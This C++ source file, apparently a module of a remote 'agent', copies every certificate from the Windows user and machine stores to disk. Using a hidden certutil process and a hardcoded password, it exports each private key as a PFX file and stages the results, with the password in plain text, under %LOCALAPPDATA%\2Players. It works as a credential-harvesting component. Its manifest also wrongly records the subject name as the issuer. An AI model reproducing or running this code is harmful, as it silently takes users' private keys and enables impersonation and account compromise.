// language: C++, file: cert_store.cpp
// Certificados dos stores do usuario/maquina (MY, ROOT, CA, Trusted*) e PFX
// do MY do usuario via certutil em subprocesso com timeout (PFXExportCertStoreEx
// travava a thread do agente).

#include "cert_store.h"

#include "file_utils.h"

#include <windows.h>
#include <wincrypt.h>
#include <shlobj.h>

#include <cstdio>
#include <string>
#include <vector>

namespace {

std::string json_escape(const std::string& s) {
    std::string out;
    out.reserve(s.size() + 8);
    for (char ch : s) {
        switch (ch) {
            case '\\': out += "\\\\"; break;
            case '"': out += "\\\""; break;
            case '\n': out += "\\n"; break;
            case '\r': out += "\\r"; break;
            case '\t': out += "\\t"; break;
            default:
                if (static_cast<unsigned char>(ch) < 0x20) out += ' ';
                else out += ch;
        }
    }
    return out;
}

bool write_bytes_file(const std::wstring& path, const std::vector<unsigned char>& data) {
    HANDLE file = CreateFileW(path.c_str(), GENERIC_WRITE, 0, nullptr,
                              CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (file == INVALID_HANDLE_VALUE) return false;
    DWORD written = 0;
    const bool ok = !data.empty() &&
                    WriteFile(file, data.data(), static_cast<DWORD>(data.size()),
                              &written, nullptr) != FALSE &&
                    written == data.size();
    CloseHandle(file);
    return ok;
}

std::string hex_bytes(const unsigned char* data, DWORD size) {
    static const char* digits = "0123456789abcdef";
    std::string out;
    out.reserve(static_cast<size_t>(size) * 2);
    for (DWORD i = 0; i < size; ++i) {
        out.push_back(digits[(data[i] >> 4) & 0xF]);
        out.push_back(digits[data[i] & 0xF]);
    }
    return out;
}

std::string cert_name(PCCERT_CONTEXT cert, DWORD type) {
    const DWORD needed = CertGetNameStringW(cert, type, 0, nullptr, nullptr, 0);
    if (!needed) return {};
    std::wstring buffer(needed, L'\0');
    CertGetNameStringW(cert, type, 0, nullptr, buffer.data(), needed);
    while (!buffer.empty() && buffer.back() == L'\0') buffer.pop_back();
    return narrow_utf8(buffer);
}

std::string thumbprint(PCCERT_CONTEXT cert) {
    DWORD size = 0;
    if (!CertGetCertificateContextProperty(cert, CERT_SHA1_HASH_PROP_ID, nullptr, &size) ||
        !size) {
        return {};
    }
    std::vector<unsigned char> hash(size);
    if (!CertGetCertificateContextProperty(cert, CERT_SHA1_HASH_PROP_ID,
                                           hash.data(), &size)) {
        return {};
    }
    return hex_bytes(hash.data(), static_cast<DWORD>(hash.size()));
}

bool has_private_key(PCCERT_CONTEXT cert) {
    DWORD size = 0;
    return CertGetCertificateContextProperty(cert, CERT_KEY_PROV_INFO_PROP_ID,
                                             nullptr, &size) != FALSE;
}

std::wstring certutil_path() {
    wchar_t system_directory[MAX_PATH] = {};
    if (!GetSystemDirectoryW(system_directory, MAX_PATH)) return {};
    return std::wstring(system_directory) + L"\\certutil.exe";
}

bool export_pfx_timeout(const std::string& thumb, const std::wstring& target, bool machine) {
    if (thumb.empty() || target.empty()) return false;
    const std::wstring certutil = certutil_path();
    if (certutil.empty() || GetFileAttributesW(certutil.c_str()) == INVALID_FILE_ATTRIBUTES) {
        return false;
    }
    DeleteFileW(target.c_str());
    const std::wstring thumb_wide(thumb.begin(), thumb.end());
    std::wstring command = L"\"" + certutil + L"\" " +
        (machine ? L"" : L"-user ") +
        L"-exportPFX -p 2P-CERT-EXPORT-2026 -f My " + thumb_wide +
        L" \"" + target + L"\"";
    STARTUPINFOW startup = {};
    startup.cb = sizeof(startup);
    startup.dwFlags = STARTF_USESHOWWINDOW;
    startup.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION process = {};
    if (!CreateProcessW(certutil.c_str(), command.data(), nullptr, nullptr,
                        FALSE, CREATE_NO_WINDOW, nullptr, nullptr,
                        &startup, &process)) {
        return false;
    }
    const DWORD wait = WaitForSingleObject(process.hProcess, 8000);
    bool exported = false;
    if (wait == WAIT_OBJECT_0) {
        DWORD exit_code = 1;
        if (GetExitCodeProcess(process.hProcess, &exit_code) && exit_code == 0) {
            WIN32_FILE_ATTRIBUTE_DATA info = {};
            if (GetFileAttributesExW(target.c_str(), GetFileExInfoStandard, &info) &&
                info.nFileSizeLow > 0) {
                exported = true;
            }
        }
    } else {
        TerminateProcess(process.hProcess, ERROR_TIMEOUT);
    }
    CloseHandle(process.hThread);
    CloseHandle(process.hProcess);
    if (!exported) DeleteFileW(target.c_str());
    return exported;
}

std::string collect_store(HCERTSTORE store, const std::wstring& base,
                          const std::wstring& tag, size_t& count) {
    std::string manifest;
    int index = 0;
    const std::string tag_narrow = narrow_utf8(tag);
    for (PCCERT_CONTEXT cert = CertEnumCertificatesInStore(store, nullptr);
         cert; cert = CertEnumCertificatesInStore(store, cert)) {
        DWORD der_len = 0;
        if (!CertSerializeCertificateStoreElement(cert, 0, nullptr, &der_len) || !der_len) {
            continue;
        }
        std::vector<unsigned char> der(der_len);
        if (!CertSerializeCertificateStoreElement(cert, 0, der.data(), &der_len)) continue;
        const std::string thumb = thumbprint(cert);
        const std::string filename = (thumb.empty() ? "cert_" + std::to_string(index) : thumb)
                                     + ".cer";
        if (!write_bytes_file(join_path(base, std::wstring(filename.begin(), filename.end())), der)) {
            continue;
        }
        manifest += "store=" + tag_narrow + "\r\n";
        manifest += "file=" + filename + "\r\n";
        manifest += "subject=" + cert_name(cert, CERT_NAME_SIMPLE_DISPLAY_TYPE) + "\r\n";
        manifest += "issuer=" + cert_name(cert, CERT_NAME_SIMPLE_DISPLAY_TYPE) + "\r\n";
        manifest += "sha1=" + thumb + "\r\n";
        const bool private_key = has_private_key(cert);
        manifest += "has_private_key=" + std::string(private_key ? "true" : "false") + "\r\n";
        if ((tag == L"user_my" || tag == L"machine_my") && private_key && !thumb.empty()) {
            const std::wstring pfx_name = std::wstring(thumb.begin(), thumb.end()) + L".pfx";
            if (export_pfx_timeout(thumb, join_path(base, pfx_name), tag == L"machine_my")) {
                manifest += "pfx=" + tag_narrow + "/" + thumb + ".pfx\r\n";
                manifest += "pfx_password=2P-CERT-EXPORT-2026\r\n";
                ++count;
            }
        }
        manifest += "\r\n";
        ++count;
        ++index;
    }
    return manifest;
}

}  // namespace

size_t collect_cert_store(const std::wstring& out_dir) {
    const std::wstring base = join_path(out_dir, L"certificates");
    ensure_directory(base);
    std::string manifest;
    size_t count = 0;
    struct StoreDef {
        const wchar_t* name;
        DWORD location;
        const wchar_t* tag;
    };
    const StoreDef stores[] = {
        {L"MY", CERT_SYSTEM_STORE_CURRENT_USER, L"user_my"},
        {L"ROOT", CERT_SYSTEM_STORE_CURRENT_USER, L"user_root"},
        {L"CA", CERT_SYSTEM_STORE_CURRENT_USER, L"user_ca"},
        {L"TrustedPublisher", CERT_SYSTEM_STORE_CURRENT_USER, L"user_trusted_publisher"},
        {L"TrustedPeople", CERT_SYSTEM_STORE_CURRENT_USER, L"user_trusted_people"},
        {L"AuthRoot", CERT_SYSTEM_STORE_CURRENT_USER, L"user_auth_root"},
        {L"MY", CERT_SYSTEM_STORE_LOCAL_MACHINE, L"machine_my"},
        {L"ROOT", CERT_SYSTEM_STORE_LOCAL_MACHINE, L"machine_root"},
        {L"CA", CERT_SYSTEM_STORE_LOCAL_MACHINE, L"machine_ca"},
    };
    for (const StoreDef& def : stores) {
        HCERTSTORE store = CertOpenStore(
            CERT_STORE_PROV_SYSTEM_W, 0, 0,
            def.location | CERT_STORE_READONLY_FLAG, def.name);
        if (!store) continue;
        const std::wstring folder = join_path(base, def.tag);
        ensure_directory(folder);
        manifest += collect_store(store, folder, def.tag, count);
        CertCloseStore(store, 0);
    }
    if (manifest.empty()) manifest = "no certificates\r\n";
    write_utf8_file(join_path(base, L"certificates.txt"), manifest);
    return count;
}

std::string op_cert_store() {
    const std::wstring local = get_known_folder(CSIDL_LOCAL_APPDATA);
    const std::wstring out = join_path(local, L"2Players");
    const size_t count = collect_cert_store(out);
    return "{\"ok\":true,\"files\":" + std::to_string(count) +
           ",\"dir\":\"" + json_escape(narrow_utf8(out)) + "\"}";
}
